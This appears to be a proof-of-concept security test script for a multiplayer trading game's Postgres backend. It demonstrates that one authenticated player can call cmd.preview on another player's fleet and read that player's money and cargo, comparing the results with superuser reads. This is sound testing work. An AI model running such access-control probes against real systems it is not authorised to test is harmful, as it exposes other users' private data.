// Proof of the cmd.preview finding with a DOCKED victim (B2): A previews orders on B2's fleet and reads B2's purse / cargo.
import { setup, asRole, UA } from './sec-lib.mjs'
const { db, q, door } = await setup()
const U2 = '00000000-aaaa-4000-8000-0000000000b2'
console.log('found B2:', JSON.stringify(await door(U2, `select cmd.found_house('Zorblax Docked','PRT') as result`)).slice(0, 80))
const f2 = (await q(`select f.id fid, p.id pid from public.fleets f join public.players p on p.id=f.player_id where p.auth_uid=$1`, [U2]))[0]
console.log('B2 buys 7 anise:', (await door(U2, `select cmd.issue($1::uuid,'BUY anise 7') as result`, [f2.fid]))?.ok)
const truth = (await q(`select p.ducats, (select string_agg(c::text,';') from public.fleet_cargo c where c.fleet_id=$1) cargo from public.players p where p.id=$2`, [f2.fid, f2.pid]).catch(() => q(`select ducats from public.players where id=$1`, [f2.pid])))[0]
console.log('TRUTH (superuser) B2 purse:', truth.ducats)
const as = async (sql, p) => { let o; try { await db.transaction(async (tx) => { await asRole(tx, 'authenticated', UA); try { o = JSON.stringify((await tx.query(sql, p)).rows[0].r) } catch (e) { o = 'ERR ' + e.message } throw 1 }) } catch {} return o }
for (const t of ['BUY anise 999999', 'SELL anise ALL', 'BUY anise 1', 'REPAIR', 'PROVISION FULL', 'HIRE 500']) console.log(`A previews on B2's fleet: ${t.padEnd(18)}`, (await as(`select cmd.preview($1::uuid,$2,null) r`, [f2.fid, t])).replace(/"parsed":\{[^}]*\}\},?/, '').slice(0, 420))
await db.close()
